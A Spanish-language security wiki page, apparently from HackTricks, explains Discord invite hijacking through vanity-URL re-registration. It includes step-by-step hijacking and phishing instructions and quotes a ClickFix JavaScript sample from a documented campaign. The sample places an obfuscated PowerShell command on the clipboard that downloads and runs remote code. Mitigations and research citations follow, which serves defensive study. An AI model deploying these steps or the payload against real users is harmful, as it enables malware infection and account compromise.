# <span class="translation-source-anchor" id="discord-invite-hijacking"></span>Secuestro de invitaciones de Discord

{{#include ../../banners/hacktricks-training.md}}

El secuestro de invitaciones de Discord aprovecha las reglas de reutilización de los enlaces personalizados: un código de invitación temporal vencido, o un código permanente eliminado compuesto únicamente por letras minúsculas y dígitos, puede registrarse como enlace personalizado en un servidor con el nivel 3 de mejoras. Un enlace personalizado también puede quedar disponible cuando el servidor original pierde su mejora de nivel 3; en el caso de una invitación temporal en mayúsculas, un atacante puede registrar previamente la versión en minúsculas del enlace personalizado mientras la invitación normal sigue activa, pero la redirección comienza únicamente cuando vence esa invitación.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="invite-types-and-hijack-risk"></span>Tipos de invitación y riesgo de secuestro

El riesgo observado varía según el tipo de invitación:<sup>[[1]](#references)[[2]](#references)</sup>

| Tipo de invitación           | ¿Se puede secuestrar? | Condición / comentarios                                                                                       |
|-----------------------|-------------|------------------------------------------------------------------------------------------------------------|
| Enlace de invitación temporal | ✅          | Al vencer, el código queda disponible y un servidor con mejoras puede volver a registrarlo como URL personalizada. |
| Enlace de invitación permanente | ⚠️          | Si se elimina y consta únicamente de letras minúsculas y dígitos, el código puede volver a quedar disponible.        |
| Enlace personalizado    | ✅          | Si el servidor original pierde su mejora de nivel 3, su invitación personalizada queda disponible para que se registre de nuevo.    |

## <span class="translation-source-anchor" id="exploitation-steps"></span>Pasos para la explotación

1. Reconocimiento
   - Supervisa fuentes públicas (foros, redes sociales, canales de Telegram) en busca de enlaces de invitación que coincidan con el patrón `discord.gg/{code}` o `discord.com/invite/{code}`.<sup>[[1]](#references)</sup>
   - Recopila los códigos de invitación que te interesen (temporales o personalizados).<sup>[[1]](#references)</sup>
2. Registro previo
   - Crea o utiliza un servidor de Discord existente con privilegios de mejora de nivel 3.<sup>[[1]](#references)[[2]](#references)</sup>
   - En **Ajustes del servidor → URL personalizada**, intenta asignar el código de invitación objetivo. Si se acepta, el código queda reservado por el servidor malicioso.<sup>[[1]](#references)</sup>
3. Activación del secuestro
   - En el caso de las invitaciones temporales, espera a que venza la invitación original (o elimínala manualmente si controlas la fuente).<sup>[[1]](#references)</sup>
   - En los códigos que contienen mayúsculas, la variante en minúsculas se puede reclamar de inmediato, aunque la redirección solo se activa tras el vencimiento.<sup>[[1]](#references)</sup>
4. Redirección silenciosa
   - Cuando el secuestro está activo, quienes visitan el enlace antiguo son redirigidos sin interrupciones al servidor controlado por el atacante.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="phishing-flow-via-discord-server"></span>Flujo de phishing mediante un servidor de Discord

1. Restringe los canales del servidor para que solo sea visible un canal **#verify** .<sup>[[1]](#references)</sup>
2. Implementa un bot (p. ej., **Safeguard#0786**) que solicite a los recién llegados que se verifiquen mediante OAuth2.<sup>[[1]](#references)</sup>
3. El bot redirige a los usuarios a un sitio de phishing (p. ej., `captchaguard.me`) bajo el pretexto de un CAPTCHA o un paso de verificación.<sup>[[1]](#references)</sup>
4. Implementa el truco de UX **ClickFix** :<sup>[[1]](#references)</sup>
   - Muestra un mensaje que indique que el CAPTCHA no funciona.
   - Indica a los usuarios que abran el cuadro de diálogo **Win+R** , peguen un comando de PowerShell precargado y pulsen Intro.

### <span class="translation-source-anchor" id="clickfix-clipboard-injection-example"></span>Ejemplo de inyección en el portapapeles con ClickFix

La campaña usó JavaScript para copiar un comando malicioso de PowerShell al portapapeles:<sup>[[1]](#references)</sup>

```javascript
// Copy malicious PowerShell command to clipboard
const cmd = `powershell -NoExit -Command "$r='NJjeywEMXp3L3Fmcv02bj5ibpJWZ0NXYw9yL6MHc0RHa';` +
            `$u=($r[-1..-($r.Length)]-join '');` +
            `$url=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($u));` +
            `iex (iwr -Uri $url)"`;
navigator.clipboard.writeText(cmd);
```

Este método evita las descargas directas de archivos y aprovecha elementos de interfaz conocidos para reducir las sospechas de los usuarios.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="mitigations"></span>Medidas de mitigación

- Da preferencia a los enlaces de invitación permanentes y asegúrate de que el código contenga al menos una letra mayúscula; los códigos permanentes eliminados que contienen mayúsculas no se pueden reutilizar como enlaces personalizados.<sup>[[1]](#references)</sup>
- Rota periódicamente los códigos de invitación y revoca los enlaces antiguos.
- Supervisa el estado de las mejoras del servidor de Discord y las reclamaciones de URL personalizada.<sup>[[1]](#references)[[2]](#references)</sup>
- Enseña a los usuarios a verificar la autenticidad del servidor y a evitar ejecutar comandos pegados desde el portapapeles.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [De la confianza a la amenaza: invitaciones de Discord secuestradas utilizadas para distribuir malware en varias etapas](https://research.checkpoint.com/2025/from-trust-to-threat-hijacked-discord-invites-used-for-multi-stage-malware-delivery/)
- [2] [Enlace de invitación personalizado – Ayuda de Discord](https://support.discord.com/hc/en-us/articles/115001542132-Custom-Invite-Link)

{{#include ../../banners/hacktricks-training.md}}
